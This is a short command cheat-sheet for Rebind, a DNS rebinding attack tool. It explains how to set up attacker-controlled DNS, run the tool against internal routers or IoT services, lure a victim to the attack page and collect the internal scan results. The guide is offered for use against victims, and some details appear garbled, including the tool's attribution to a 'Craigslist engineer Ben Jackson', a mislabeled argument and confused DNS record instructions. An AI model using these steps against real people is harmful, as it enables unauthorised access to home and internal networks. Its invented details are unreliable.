# Introduction

+ Rebind is a DNS rebinding attack tool that lets an external web page interact with internal network services (routers, intranet hosts) by defeating the same-origin policy.
+ It binds a public hostname to alternating IPs — first your machine, then the internal target — so the browser follows along unknowingly.
+ Classic targets: home routers with web UIs, internal admin panels, IoT devices.
+ Written in Ruby; comes from Craigslist engineer Ben Jackson.

# Commands

1. **Run a rebinding attack against a known internal target:**
```bash
$ sudo rebind 0.0.0.0 target.com routerip:80
```
+ Argument meaning: `<your-external-ip> <owned-domain> <internal-target:host>`.
+ Passing `0.0.0.0` makes rebind auto-detect your external IP.

2. **Set up the prerequisite DNS glue record:**
+ Before running, your domain's nameserver must point e.g. `target.com` back at your attacking host:
```bash
$ # At your DNS registrar: A record target.com -> <your-ip>, NS record rebind.target.com -> your IP
```

3. **Lure a victim to your rebinding page:**
+ When the victim browses `http://target.com`, rebind serves the attack page that XHR-scans `http://internal-target`.
+ Results of the internal scan are sent back to your attacking host:
```bash
$ tail -f rebind.log
```

4. **Serve a custom payload target (different port/service):**
```bash
$ sudo rebind 0.0.0.0 target.com routerip:8080
```
+ Change the last arg to bind against an internal service on another port (8080, 443, admin ports).

## Options

+ Argument 1 — attacker external IP (`0.0.0.0` = auto-detect).
+ Argument 2 — the attacker-controllable domain the victim visits.
+ Argument 3 — the internal `host:port` you want to silently fetch.
+ Logs activity to `rebind.log` in the working directory.

## Notes

+ Requires control of DNS for a domain you own — every rebinding attack hinges on that.
+ Modern browsers (Chrome, Firefox) have partial rebinding defenses using `Host` header checks and extended DNS TTL minimums — success is best against old firmware/IoT.
+ To test locally, hold a local `dnsmasq` or modify `/etc/hosts` to simulate the glue record.
+ Kali: `apt install rebind` (pkg name `rebind` or `dns-rebind` depending on release).
+ Arch: kit found on GitHub (jbang/rebind), no AUR package — clone and install Ruby + `sinatra` gems first.
